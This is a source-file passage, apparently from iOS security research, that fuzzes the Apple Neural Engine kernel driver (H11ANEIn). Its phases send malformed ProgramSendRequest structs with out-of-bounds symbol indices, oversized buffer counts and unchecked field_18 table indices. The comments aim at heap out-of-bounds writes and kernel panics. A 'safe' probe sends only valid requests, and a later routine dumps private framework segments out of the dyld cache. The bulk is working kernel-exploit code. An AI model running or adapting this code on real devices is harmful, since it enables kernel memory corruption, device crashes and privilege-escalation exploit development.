    if (!md) { sum_line("anereq: modelAtURL nil"); return; }
    NSError *err = nil;
    ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
        anec, @selector(compileModel:options:qos:error:), md, opts, 2, &err);
    err = nil;
    ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
        anec, @selector(doLoadModel:options:qos:error:), md, opts, 2, &err);
    unsigned long long ph = [[md valueForKey:@"programHandle"]
                             unsignedLongLongValue];
    sum_line("anereq: load handle=%#llx err=%@", ph,
             err.localizedDescription);
    if (!ph) { log_line("[i] anereq: no programHandle, skip\n"); return; }

    // surfaces
    IOSurfaceRef inout = ane_mk_surface(0x4000, 0x4000);
    IOSurfaceRef wsurf = ane_mk_surface(0x4000, 0x4000);
    if (!inout || !wsurf) { sum_line("anereq: IOSurfaceCreate fail"); return; }
    uint32_t inoutID = IOSurfaceGetID(inout);
    uint32_t wID = IOSurfaceGetID(wsurf);
    sum_line("anereq: surfaces inout=%u w=%u", inoutID, wID);

    // open H11ANEIn user client type 1
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault,
        IOServiceMatching("H11ANEIn"));
    if (!svc) { sum_line("anereq: no H11ANEIn service"); return; }
    io_connect_t conn = IO_OBJECT_NULL;
    kern_return_t okr = IOServiceOpen(svc, mach_task_self(), 1, &conn);
    IOObjectRelease(svc);
    if (okr != KERN_SUCCESS || !conn) {
        sum_line("anereq: IOServiceOpen kr=%#x", okr); return;
    }
    log_line("[i] anereq: H11ANEIn conn=%u open\n", conn);

    // sel0 DeviceOpen: 88B struct in/out
    struct ANEDevInfo din; memset(&din, 0, sizeof(din));
    din.f[0] = ph;
    uint8_t dinout[88]; memset(dinout, 0, sizeof(dinout));
    size_t dosz = sizeof(dinout);
    kern_return_t dkr = IOConnectCallStructMethod(conn, 0,
        &din, sizeof(din), dinout, &dosz);
    sum_line("anereq: DeviceOpen kr=%#x outsz=%zu", dkr, dosz);
    log_line("[i] anereq: devopen out: %02x%02x%02x%02x %02x%02x%02x%02x\n",
             dinout[0],dinout[1],dinout[2],dinout[3],
             dinout[4],dinout[5],dinout[6],dinout[7]);

    // wake port for async sel2
    mach_port_t wake = MACH_PORT_NULL;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wake);
    mach_port_insert_right(mach_task_self(), wake, wake,
                           MACH_MSG_TYPE_MAKE_SEND);

    // request struct
    struct ANEReqArgs *rq = calloc(1, sizeof(*rq));
    rq->programHandle = ph;
    rq->total_OutputBuffers = 1;
    rq->outputBufferSurfaceId[0] = inoutID;
    rq->weightsBufferSurfaceId = wID;
    rq->total_InputBuffers = 2;
    rq->inputBufferSurfaceId[0] = inoutID;
    rq->inputBufferSurfaceId[1] = inoutID;
    rq->inputBufferSymbolIndex[0] = 0;
    rq->inputBufferSymbolIndex[1] = 1;

    // struct input = {ptr, size} 16 bytes, selector 2 async
    uint64_t sin[2] = { (uint64_t)rq, sizeof(*rq) };
    kern_return_t skr = IOConnectCallAsyncMethod(conn, 2, wake,
        NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
    sum_line("anereq: baseline SendRequest kr=%#x", skr);
    usleep(200000);

    // OOB sweep: symbolIndex beyond program symbol count
    static const int idxs[] = { 2, 4, 8, 16, 32, 64, 100, 127, -1 };
    static const int cnts[] = { 4, 8, 16, 64, 255 };
    int sent = 0;
    for (int ci = 0; ci < 5; ci++) {
        for (int ii = 0; ii < 9; ii++) {
            memset(rq, 0, sizeof(*rq));
            rq->programHandle = ph;
            rq->total_OutputBuffers = 1;
            rq->outputBufferSurfaceId[0] = inoutID;
            rq->weightsBufferSurfaceId = wID;
            rq->total_InputBuffers = cnts[ci];
            for (int k = 0; k < cnts[ci] && k < 255; k++) {
                rq->inputBufferSurfaceId[k] = inoutID;
                rq->inputBufferSymbolIndex[k] = (char)idxs[ii];
            }
            kern_return_t kr2 = IOConnectCallAsyncMethod(conn, 2, wake,
                NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
            if (kr2 != skr && kr2 != 0)
                log_line("[i] anereq: cnt=%d idx=%d kr=%#x\n",
                         cnts[ci], idxs[ii], kr2);
            sent++;
        }
        log_line("[i] anereq: sweep cnt=%d done sent=%d\n", cnts[ci], sent);
    }

    // Phase 2: DISTINCT symbolIndex per buffer -> kernel slot counter
    // (obj+0x522f4) climbs toward 0xff; memset chain at idx*0x1010 then
    // writes ~1MB past the 1MB command buffer = heap OOB zeroing.
    static const int dcnts[] = { 16, 64, 128, 200, 255 };
    for (int ci = 0; ci < 5; ci++) {
        int n = dcnts[ci];
        memset(rq, 0, sizeof(*rq));
        rq->programHandle = ph;
        rq->total_OutputBuffers = 1;
        rq->outputBufferSurfaceId[0] = inoutID;
        rq->weightsBufferSurfaceId = wID;
        rq->total_InputBuffers = n;
        for (int k = 0; k < n; k++) {
            rq->inputBufferSurfaceId[k] = inoutID;
            rq->inputBufferSymbolIndex[k] = (char)k;   // 0..254 distinct
        }
        kern_return_t kr3 = IOConnectCallAsyncMethod(conn, 2, wake,
            NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
        log_line("[i] anereq: distinct n=%d kr=%#x sent=%d\n", n, kr3, ++sent);
        usleep(100000);
    }

    // Phase 3: distinct HIGH bytes (0x80-0xff) in case kernel reads u8
    for (int ci = 0; ci < 3; ci++) {
        int n = dcnts[ci + 2];
        memset(rq, 0, sizeof(*rq));
        rq->programHandle = ph;
        rq->total_OutputBuffers = 1;
        rq->outputBufferSurfaceId[0] = inoutID;
        rq->weightsBufferSurfaceId = wID;
        rq->total_InputBuffers = n;
        for (int k = 0; k < n; k++) {
            rq->inputBufferSurfaceId[k] = inoutID;
            rq->inputBufferSymbolIndex[k] = (char)(0x80 | (k & 0x7f));
        }
        kern_return_t kr4 = IOConnectCallAsyncMethod(conn, 2, wake,
            NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
        log_line("[i] anereq: distinctHi n=%d kr=%#x sent=%d\n", n, kr4, ++sent);
        usleep(100000);
    }

    // Phase 4: many OUTPUT buffers - loop count [x26+0x14] may scale with these
    static const int ocnts[] = { 4, 16, 64, 255 };
    for (int ci = 0; ci < 4; ci++) {
        int n = ocnts[ci];
        memset(rq, 0, sizeof(*rq));
        rq->programHandle = ph;
        rq->total_OutputBuffers = n;
        rq->weightsBufferSurfaceId = wID;
        rq->total_InputBuffers = 2;
        rq->inputBufferSurfaceId[0] = inoutID;
        rq->inputBufferSurfaceId[1] = inoutID;
        rq->inputBufferSymbolIndex[0] = 0;
        rq->inputBufferSymbolIndex[1] = 1;
        for (int k = 0; k < n && k < 255; k++) {
            rq->outputBufferSurfaceId[k] = inoutID;
            rq->OutputBuffers[k] = (char)k;
        }
        kern_return_t kr5 = IOConnectCallAsyncMethod(conn, 2, wake,
            NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
        log_line("[i] anereq: outbufs n=%d kr=%#x sent=%d\n", n, kr5, ++sent);
        usleep(100000);
    }
    sum_line("anereq: sweep done sent=%d - PANIC=hit", sent);

    // Phase 5: DISTINCT IOSurfaces per buffer -> real matched-buffer count.
    // If kernel dedups by surfaceId, same-surface sweeps above never raised
    // desc+0xbe0. 220 surfaces x sequential symbolIndex -> count vs dest
    // capacity (~135 records @ obj+0xca8) is the record-overflow test.
    enum { MAXSURF = 224 };
    IOSurfaceRef surfs[MAXSURF];
    uint32_t surfIDs[MAXSURF];
    int nsurf = 0;
    for (int i = 0; i < MAXSURF; i++) {
        surfs[i] = ane_mk_surface(0x1000, 0x1000);
        if (!surfs[i]) break;
        surfIDs[i] = IOSurfaceGetID(surfs[i]);
        nsurf++;
    }
    log_line("[i] anereq: phase5 nsurf=%d\n", nsurf);
    int pcnts[] = { 64, 100, 130, 140, 160, 200, nsurf };
    for (int ci = 0; ci < 7; ci++) {
        int n = pcnts[ci];
        if (n > nsurf || n > 255) continue;
        for (int pi = 0; pi < 4; pi++) {
            memset(rq, 0, sizeof(*rq));
            rq->programHandle = ph;
            rq->procedureId = pi;
            rq->total_OutputBuffers = 1;
            rq->outputBufferSurfaceId[0] = surfIDs[0];
            rq->weightsBufferSurfaceId = wID;
            rq->total_InputBuffers = n;
            for (int k = 0; k < n; k++) {
                rq->inputBufferSurfaceId[k] = surfIDs[k];
                rq->inputBufferSymbolIndex[k] = (char)(k & 0xff);
            }
            kern_return_t kr6 = IOConnectCallAsyncMethod(conn, 2, wake,
                NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
            log_line("[i] anereq: p5 n=%d proc=%d kr=%#x sent=%d\n",
                     n, pi, kr6, ++sent);
            usleep(80000);
        }
    }
    // Phase 6: same but output buffers distinct surfaces too
    for (int ci = 2; ci < 6; ci++) {
        int n = pcnts[ci];
        if (n > nsurf) continue;
        memset(rq, 0, sizeof(*rq));
        rq->programHandle = ph;
        rq->total_InputBuffers = 2;
        rq->inputBufferSurfaceId[0] = surfIDs[0];
        rq->inputBufferSurfaceId[1] = surfIDs[1];
        rq->inputBufferSymbolIndex[0] = 0;
        rq->inputBufferSymbolIndex[1] = 1;
        rq->weightsBufferSurfaceId = wID;
        rq->total_OutputBuffers = n;
        for (int k = 0; k < n; k++) {
            rq->outputBufferSurfaceId[k] = surfIDs[k];
            rq->OutputBuffers[k] = (char)(k & 0xff);
        }
        kern_return_t kr7 = IOConnectCallAsyncMethod(conn, 2, wake,
            NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
        log_line("[i] anereq: p6 outbufs n=%d kr=%#x sent=%d\n", n, kr7, ++sent);
        usleep(80000);
    }
    // Phase 7: idx-sweep. Kernel parse func 0x8c7651c reads reqctx+0x18
    // and uses it UNCHECKED as index into db_obj+0x72770 desc table
    // (128 entries x 0xc08). reqctx+0x18 is fed by a user request field;
    // sweep every scalar candidate with values >=0x80 (OOB range).
    // total_InputBuffers alone = V tests the count-field-as-index path
    // (arrays left minimal -> if kernel indexes before validating, OOB).
    {
        static const uint32_t ivals[] = { 0x80, 0x88, 0x90, 0xa0, 0xc0, 0xff };
        // field offsets into ANEReqArgs to mutate
        struct { uint32_t off; int wide; const char *nm; } cand[] = {
            { 0x10, 0, "procId" },   // procedureId u32
            { 0x14, 0, "f14" },      // field_14 u32
            { 0x18, 1, "f18" },      // field_18 u64
            { 0x20, 1, "f20" },      // field_20 u64
            { 0x28, 0, "totIn" },    // total_InputBuffers (raw count)
            { 0x528,0, "totOut" },   // total_OutputBuffers
            { 0xa28,0, "totInter" }, // total_IntermediateBuffers (only 3 ids!)
        };
        for (unsigned ci = 0; ci < sizeof(cand)/sizeof(cand[0]); ci++) {
            for (unsigned vi = 0; vi < sizeof(ivals)/sizeof(ivals[0]); vi++) {
                memset(rq, 0, sizeof(*rq));
                rq->programHandle = ph;
                rq->total_OutputBuffers = 1;
                rq->outputBufferSurfaceId[0] = surfIDs[0];
                rq->weightsBufferSurfaceId = wID;
                rq->total_InputBuffers = 2;
                rq->inputBufferSurfaceId[0] = surfIDs[0];
                rq->inputBufferSurfaceId[1] = surfIDs[1];
                rq->inputBufferSymbolIndex[0] = 0;
                rq->inputBufferSymbolIndex[1] = 1;
                uint32_t v = ivals[vi];
                if (cand[ci].wide) {
                    *(uint64_t *)((char *)rq + cand[ci].off) = v;
                } else {
                    *(uint32_t *)((char *)rq + cand[ci].off) = v;
                }
                // totIn/totOut/totInter huge but arrays zeroed -> surfaceId=0;
                // kernel may index first anyway.
                kern_return_t kr8 = IOConnectCallAsyncMethod(conn, 2, wake,
                    NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
                log_line("[i] anereq: p7 %s=%#x kr=%#x sent=%d\n",
                         cand[ci].nm, v, kr8, ++sent);
                usleep(60000);
            }
        }
        // raw-count paths: count = V with only first entries real
        // -> tests whether the count field itself is the desc index
        for (unsigned vi = 0; vi < sizeof(ivals)/sizeof(ivals[0]); vi++) {
            uint32_t v = ivals[vi];
            memset(rq, 0, sizeof(*rq));
            rq->programHandle = ph;
            rq->total_OutputBuffers = 1;
            rq->outputBufferSurfaceId[0] = surfIDs[0];
            rq->weightsBufferSurfaceId = wID;
            rq->total_InputBuffers = v;
            rq->inputBufferSurfaceId[0] = surfIDs[0];
            rq->inputBufferSurfaceId[1] = surfIDs[1];
            rq->inputBufferSymbolIndex[0] = 0;
            rq->inputBufferSymbolIndex[1] = 1;
            rq->total_IntermediateBuffers = v;   // only 3 id slots exist
            kern_return_t kr9 = IOConnectCallAsyncMethod(conn, 2, wake,
                NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
            log_line("[i] anereq: p7 rawcnt in=%#x inter=%#x kr=%#x sent=%d\n",
                     v, v, kr9, ++sent);
            usleep(60000);
        }
        sum_line("anereq: phase7 idxsweep done sent=%d - PANIC=hit", sent);

        // Phase 7b: field_18 deep sweep. Static RE: reqctx = kernel copy
        // of H11ANEProgramRequestArgsStruct; reqctx+0x18 = field_18 (u64)
        // used UNCHECKED as desc-table index (stride 0xc08, 128 entries)
        // in parse 0x8c7651c AND as w2 slot in record-builder 0x8c73c28.
        // weightBufs leaves field_18=0 -> idx 0. We sweep fine-grained
        // 0x80-0xff plus huge u32 values: idx*0xc08 up to ~12TB -> the
        // desc read itself hits unmapped memory -> clean panic proof.
        {
            static const uint64_t fv[] = {
                0x80,0x88,0x90,0x98,0xa0,0xa8,0xb0,0xb8,0xc0,0xc8,0xd0,0xd8,
                0xe0,0xe8,0xf0,0xf8,0x100,0x108,0x110,0x120,0x140,0x180,
                0x200,0x400,0x1000,0x8000,0x10000,0x100000,0x7fffffff,
                0xffffffffULL,0x100000000ULL
            };
            for (unsigned vi = 0; vi < sizeof(fv)/sizeof(fv[0]); vi++) {
                memset(rq, 0, sizeof(*rq));
                rq->programHandle = ph;
                rq->total_OutputBuffers = 1;
                rq->outputBufferSurfaceId[0] = surfIDs[0];
                rq->weightsBufferSurfaceId = wID;
                rq->total_InputBuffers = 2;
                rq->inputBufferSurfaceId[0] = surfIDs[0];
                rq->inputBufferSurfaceId[1] = surfIDs[1];
                rq->inputBufferSymbolIndex[0] = 0;
                rq->inputBufferSymbolIndex[1] = 1;
                rq->field_18 = fv[vi];
                kern_return_t krA = IOConnectCallAsyncMethod(conn, 2, wake,
                    NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
                log_line("[i] anereq: p7b f18=%#llx kr=%#x sent=%d\n",
                         fv[vi], krA, ++sent);
                usleep(60000);
            }
            sum_line("anereq: phase7b f18 sweep done sent=%d", sent);
        }

        // Phase 7c: packed field_18/field_20 hypothesis. Static RE of parse
        // 0x8c7651c shows reqctx fields +0x10/+0x14/+0x18/+0x1c align EXACTLY
        // with user struct procedureId/field_14/field_18(lo,hi). If reqctx is
        // a verbatim copy of the user header then reqctx+0x18 = field_18 LOW32
        // (the desc idx) AND reqctx+0x1c = field_18 HIGH32 (a count the kernel
        // may require >0 to reach the vulnerable path). p7b used field_18=idx
        // (high32=0) -> count 0 -> possible early-exit before desc lookup.
        // Here we pack (count<<32)|idx so both halves are nonzero.
        {
            static const uint64_t iv[] = { 0x80,0x90,0xa0,0xc0,0xe0,0x100,0x140,0x200 };
            static const uint32_t cv[] = { 1,2,4,8,0x10,0x100 };
            for (unsigned fi = 0; fi < 2; fi++) {           // 0=field_18,1=field_20
              for (unsigned ci = 0; ci < sizeof(cv)/sizeof(cv[0]); ci++) {
                for (unsigned ii = 0; ii < sizeof(iv)/sizeof(iv[0]); ii++) {
                    memset(rq, 0, sizeof(*rq));
                    rq->programHandle = ph;
                    rq->total_OutputBuffers = 1;
                    rq->outputBufferSurfaceId[0] = surfIDs[0];
                    rq->weightsBufferSurfaceId = wID;
                    rq->total_InputBuffers = 2;
                    rq->inputBufferSurfaceId[0] = surfIDs[0];
                    rq->inputBufferSurfaceId[1] = surfIDs[1];
                    rq->inputBufferSymbolIndex[0] = 0;
                    rq->inputBufferSymbolIndex[1] = 1;
                    uint64_t packed = ((uint64_t)cv[ci] << 32) | iv[ii];
                    if (fi == 0) rq->field_18 = packed; else rq->field_20 = packed;
                    kern_return_t krB = IOConnectCallAsyncMethod(conn, 2, wake,
                        NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
                    log_line("[i] anereq: p7c %s=(%x<<32|%llx) kr=%#x sent=%d\n",
                             fi?"f20":"f18", cv[ci], iv[ii], krB, ++sent);
                    usleep(60000);
                }
              }
            }
            sum_line("anereq: phase7c packed sweep done sent=%d - PANIC=hit", sent);
        }
    }
    sum_line("anereq: phase5/6 done sent=%d", sent);
    free(rq);
    IOServiceClose(conn);
    log_line("[i] anereq: done\n");
}

// ===== SAFE ANE probe: valid requests only, ZERO OOB, cannot panic =====
// Same setup as ane_req_probe (load hwx model, 2 IOSurfaces, H11ANEIn
// conn, sel0 DeviceOpen, sel2 ProgramSendRequest) but ONLY sends
// in-bounds requests: idx stays 0, counts within array bounds, all
// surfaceIds valid. Purpose: confirm the ANE direct path works on
// 18.7.8, capture baseline kr codes + IOSurfaceGetID range + whether
// field_18/procedureId in-bounds values change kr. No heap corruption.
// NSError -> static C string (snprintf cannot format %@)
static const char *nserr_str(NSError *e)
{
    static char buf[1024];
    if (!e) return "nil";
    NSString *s = [NSString stringWithFormat:@"%@|%@|%ld|%@",
                   e.domain, e.localizedDescription, (long)e.code, e.userInfo];
    snprintf(buf, sizeof(buf), "%s", s.UTF8String);
    return buf;
}

static void ane_safe_probe(void)
{
    // mirror sum_line -> log file so diagnostics are pullable via AFC
#define sum_line(...) do { char _sb[512]; snprintf(_sb, sizeof(_sb), __VA_ARGS__); log_line("%s\n", _sb); } while(0)
    log_line("[i] anesafe: SAFE ANE probe start (valid reqs only)\n");
    static void *ane_fw;
    if (!ane_fw)
        ane_fw = dlopen("/System/Library/PrivateFrameworks/"
                        "AppleNeuralEngine.framework/AppleNeuralEngine",
                        RTLD_NOW);
    if (!ane_fw) { sum_line("anesafe: fw dlopen fail"); return; }
    Class ANEClient = NSClassFromString(@"_ANEClient");
    Class ANEModel  = NSClassFromString(@"_ANEModel");
    if (!ANEClient || !ANEModel) { sum_line("anesafe: classes missing"); return; }

    // Correct load sequence (from CVE-2026-43748 PoC): model dir with
    // model.mil+options.plist+weights1.bin, modelAtURLWithSourceURL,
    // compileModel FIRST, then doLoadModel, then programHandle.
    NSString *model_dir = [[NSBundle mainBundle] pathForResource:@"model"
                                                            ofType:nil];
    if (!model_dir) {
        // folder-reference fallback: <bundle>/model
        NSString *cand = [[[NSBundle mainBundle] resourcePath]
                          stringByAppendingPathComponent:@"model"];
        if ([[NSFileManager defaultManager] fileExistsAtPath:cand])
            model_dir = cand;
    }
    if (!model_dir) { sum_line("anesafe: model dir missing"); return; }
    NSURL *model_url = [NSURL fileURLWithPath:model_dir isDirectory:YES];
    NSString *key = @"XVRC27/mach_msg_min/model.anehash";
    NSDictionary *opts = @{
        @"kANEFModelCacheIdentifierUsingSourceURLKey": @YES,
        @"kANEFCompilationInitiatedByE5MLKey": @YES,
        @"kANEFCompilerOptionsFilenameKey": @"options.plist",
        @"kANEFModelType": @"kANEFModelMIL",
        @"kANEFNetPlistFilenameKey": @"model.mil",
    };
    id anec = [ANEClient performSelector:@selector(sharedConnection)];
    if (!anec) { sum_line("anesafe: no sharedConnection"); return; }
    // modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:
    id md = ((id (*)(id,SEL,id,id,id,id))objc_msgSend)(
        ANEModel, @selector(modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:),
        model_url, model_url, key, nil);
    if (!md) { sum_line("anesafe: modelAtURL nil"); return; }
    NSError *err = nil;
    BOOL cok = ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
        anec, @selector(compileModel:options:qos:error:), md, opts, 2, &err);
    sum_line("anesafe: compile ok=%d err=%s", cok, nserr_str(err));
    err = nil;
    BOOL lok = ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
        anec, @selector(doLoadModel:options:qos:error:), md, opts, 2, &err);
    unsigned long long ph = 0;
    @try { ph = ((unsigned long long (*)(id,SEL))objc_msgSend)(
              md, @selector(programHandle)); } @catch (...) {}
    sum_line("anesafe: load ok=%d handle=%#llx err=%s", lok, ph, nserr_str(err));
    if (!ph) {
        // fallback: precompiled .mlmodelc (model.espresso.net inside) -
        // skip compileModel, go straight to doLoadModel.
        NSString *mcdir = [[NSBundle mainBundle] pathForResource:
                           @"XVRC27_254in_1out_addchain" ofType:@"mlmodelc"];
        if (!mcdir) mcdir = [[[NSBundle mainBundle] resourcePath]
            stringByAppendingPathComponent:@"XVRC27_254in_1out_addchain.mlmodelc"];
        sum_line("anesafe: mlmodelc fallback dir=%s", mcdir.UTF8String);
        NSURL *murl = [NSURL fileURLWithPath:mcdir isDirectory:YES];
        NSDictionary *opts2 = @{
            @"kANEFModelCacheIdentifierUsingSourceURLKey": @YES,
            @"kANEFModelType": @"kANEFModelPreCompiled",
        };
        id md2 = ((id (*)(id,SEL,id,id,id,id))objc_msgSend)(
            ANEModel, @selector(modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:),
            murl, murl, key, nil);
        if (md2) {
            NSError *err2 = nil;
            BOOL lok2 = ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
                anec, @selector(doLoadModel:options:qos:error:), md2, opts2, 2, &err2);
            unsigned long long ph2 = 0;
            @try { ph2 = ((unsigned long long (*)(id,SEL))objc_msgSend)(
                      md2, @selector(programHandle)); } @catch (...) {}
            sum_line("anesafe: mlmodelc load ok=%d handle=%#llx err=%s",
                     lok2, ph2, nserr_str(err2));
            if (ph2) { md = md2; ph = ph2; }
        } else sum_line("anesafe: mlmodelc modelAtURL nil");
        if (!ph) { log_line("[i] anesafe: no programHandle, skip\n"); return; }
    }

    IOSurfaceRef inout = ane_mk_surface(0x4000, 0x4000);
    IOSurfaceRef wsurf = ane_mk_surface(0x4000, 0x4000);
    if (!inout || !wsurf) { sum_line("anesafe: IOSurfaceCreate fail"); return; }
    uint32_t inoutID = IOSurfaceGetID(inout);
    uint32_t wID = IOSurfaceGetID(wsurf);
    uint32_t inoutID2 = IOSurfaceGetID(ane_mk_surface(0x100,0x100));
    sum_line("anesafe: IOSurfaceGetID inout=%u w=%u small=%u",
             inoutID, wID, inoutID2);

    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("H11ANEIn"));
    if (!svc) { sum_line("anesafe: no H11ANEIn service"); return; }
    io_connect_t conn = IO_OBJECT_NULL;
    kern_return_t okr = IOServiceOpen(svc, mach_task_self(), 1, &conn);
    IOObjectRelease(svc);
    if (okr != KERN_SUCCESS || !conn) {
        sum_line("anesafe: IOServiceOpen kr=%#x", okr); return;
    }
    log_line("[i] anesafe: H11ANEIn conn=%u open\n", conn);

    struct ANEDevInfo din; memset(&din, 0, sizeof(din));
    din.f[0] = ph;
    uint8_t dinout[88]; memset(dinout, 0, sizeof(dinout));
    size_t dosz = sizeof(dinout);
    kern_return_t dkr = IOConnectCallStructMethod(conn, 0,
        &din, sizeof(din), dinout, &dosz);
    sum_line("anesafe: DeviceOpen kr=%#x outsz=%zu", dkr, dosz);

    mach_port_t wake = MACH_PORT_NULL;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wake);
    mach_port_insert_right(mach_task_self(), wake, wake,
                           MACH_MSG_TYPE_MAKE_SEND);

    struct ANEReqArgs *rq = calloc(1, sizeof(*rq));
    uint64_t sin[2] = { (uint64_t)rq, sizeof(*rq) };

    // In-bounds matrix: vary ONLY fields that stay inside valid ranges.
    // field_18/procedureId get small in-bounds values (0..3) - these are
    // the idx candidates but kept < 128 so desc lookup stays in-table.
    static const uint32_t pids[] = {0,1,2,3};
    static const uint64_t f18s[] = {0,1,2,3};
    int sent = 0;
    for (unsigned a = 0; a < sizeof(pids)/sizeof(pids[0]); a++) {
      for (unsigned b = 0; b < sizeof(f18s)/sizeof(f18s[0]); b++) {
        memset(rq, 0, sizeof(*rq));
        rq->programHandle = ph;
        rq->procedureId = pids[a];
        rq->field_18 = f18s[b];          // in-bounds idx candidates
        rq->total_OutputBuffers = 1;
        rq->outputBufferSurfaceId[0] = inoutID;
        rq->weightsBufferSurfaceId = wID;
        rq->total_InputBuffers = 2;
        rq->inputBufferSurfaceId[0] = inoutID;
        rq->inputBufferSurfaceId[1] = inoutID;
        rq->inputBufferSymbolIndex[0] = 0;
        rq->inputBufferSymbolIndex[1] = 1;
        kern_return_t kr = IOConnectCallAsyncMethod(conn, 2, wake,
            NULL, 0, NULL, 0, sin, sizeof(sin), NULL, NULL, NULL, NULL);
        log_line("[i] anesafe: pid=%u f18=%llu kr=%#x sent=%d\n",
                 pids[a], f18s[b], kr, ++sent);
        usleep(80000);
      }
    }
    sum_line("anesafe: done sent=%d (all in-bounds, no OOB)", sent);
    free(rq);
    IOServiceClose(conn);
    log_line("[i] anesafe: done\n");
#undef sum_line
}

// ===== anehwx: load a SYSTEM .hwx ANE program directly (no MIL compile) =====
// weightBufs path: _ANEModel modelAtURL + _ANEClient loadModel with
// kANEFIsInMemoryModelTypeKey. System .hwx in /System/Library/ImagingNetworks
// is already compiled for THIS device's ANE subtype -> guaranteed compatible.
static void anehwx_probe(void)
{
#define sum_line(...) do { char _sb[512]; snprintf(_sb, sizeof(_sb), __VA_ARGS__); log_line("%s\n", _sb); } while(0)
    void *fw = NULL; Class MD = Nil, CL = Nil, DI = Nil;
    NSString *sub = nil, *hwx = nil, *imgdir = nil, *hwxpath = nil;
    NSString *tmp = nil, *dst = nil; NSArray *files = nil;
    NSMutableArray *cands = nil; id anec = nil, md = nil;
    NSDictionary *opts = nil, *opts2 = nil; NSError *err = nil;
    NSURL *murl = nil; BOOL ok = NO; unsigned long long ph = 0;
    char trav[0x2000]; io_service_t svc = IO_OBJECT_NULL;
    io_connect_t conn = IO_OBJECT_NULL; kern_return_t okr = 0, dkr = 0;
    uint8_t dout[88]; size_t dosz = 0; uint32_t sys_subtype = 0;
    NSString *sys_hwx = nil, *sp = nil, *bhwx = nil;
    FILE *sf = NULL; uint32_t mh[7];
    NSData *raw = nil; NSMutableData *md0 = nil; uint32_t *subp = NULL;
    NSString *compute_hwx = nil, *target = nil; uint32_t compute_sub = 0;

    log_line("[i] anehwx: HWX direct-load probe start\n");
    fw = dlopen("/System/Library/PrivateFrameworks/"
                "AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_NOW);
    if (!fw) { sum_line("anehwx: fw dlopen fail"); goto out; }
    MD = NSClassFromString(@"_ANEModel");
    CL = NSClassFromString(@"_ANEClient");
    DI = NSClassFromString(@"_ANEDeviceInfo");
    if (!MD || !CL) { sum_line("anehwx: classes missing"); goto out; }

    // 1. ane subtype string (e.g. "H11")
    @try {
        id st = ((id(*)(id,SEL))objc_msgSend)(DI, @selector(aneSubType));
        if (st) sub = [[st description] uppercaseString];
    } @catch (...) {}
    sum_line("anehwx: aneSubType=%s", sub ? sub.UTF8String : "?");

    // 1a. dump AppleNeuralEngine + Espresso (+related) framework images
    //     straight out of the dyld cache in our process -> Documents/
    {
        NSString *docdir = [NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
        const char *want_fw[] = {"AppleNeuralEngine", "Espresso",
                                 "ANECompiler", "ANEServices", "MilAneflow",
                                 "NeuralNetworks", "CoreML", NULL};
        int nmatch = 0;
        sum_line("anehwx: dyld images=%u", _dyld_image_count());
        for (uint32_t ii = 0; ii < _dyld_image_count(); ii++) {
            const char *iname = _dyld_get_image_name(ii);
            if (!iname) continue;
            int w = -1;
            for (int k = 0; want_fw[k]; k++)
                if (strstr(iname, want_fw[k])) { w = k; break; }
            if (w < 0) continue;
            nmatch++;
            const struct mach_header_64 *mhdr =
                (const struct mach_header_64 *)_dyld_get_image_header(ii);
            sum_line("anehwx:   img %s magic=%#x", iname,
                     mhdr ? mhdr->magic : 0);
            if (!mhdr || mhdr->magic != MH_MAGIC_64) continue;
            intptr_t slide = _dyld_get_image_vmaddr_slide(ii);
            // dump each sane segment separately (one seg spans to cache top)
            const char *base = strrchr(iname, '/');
            base = base ? base + 1 : iname;
            uintptr_t p = (uintptr_t)mhdr + sizeof(*mhdr);
            int ndump = 0;
            for (uint32_t lc = 0; lc < mhdr->ncmds; lc++) {
                const struct load_command *lc_ = (const void *)p;
                if (lc_->cmd == LC_SEGMENT_64) {
                    const struct segment_command_64 *sg = (const void *)p;
                    if (sg->vmsize && sg->vmsize <= 0x6000000) {
                        char sn[17]; memset(sn,0,sizeof sn);
                        memcpy(sn, sg->segname, 16);
                        char outn[300];
                        snprintf(outn, sizeof outn, "fw_%s_%s.bin",
                                 base, sn);
                        NSString *op = [docdir
                            stringByAppendingPathComponent:
                            [NSString stringWithUTF8String:outn]];
                        FILE *of =
                            fopen(op.fileSystemRepresentation, "wb");
                        if (of) {
                            size_t wr = fwrite(
                                (const void *)(sg->vmaddr + slide),
                                1, sg->vmsize, of);
                            fclose(of);
                            ndump++;
                            sum_line("anehwx:   seg %s vmsz=%#llx wr=%zu",
                                     sn, (unsigned long long)sg->vmsize, wr);
                        }
                    }
                }
                p += lc_->cmdsize;
            }
            sum_line("anehwx: dumped %s segs=%d", iname, ndump);
        }
        sum_line("anehwx: dyld matched=%d", nmatch);
    }

    // 1b. dump all methods of _ANEModel / _ANEClient to find raw-hwx loader
    {
        unsigned int mc = 0; Method *ml = NULL;
        for (int cls_i = 0; cls_i < 2; cls_i++) {
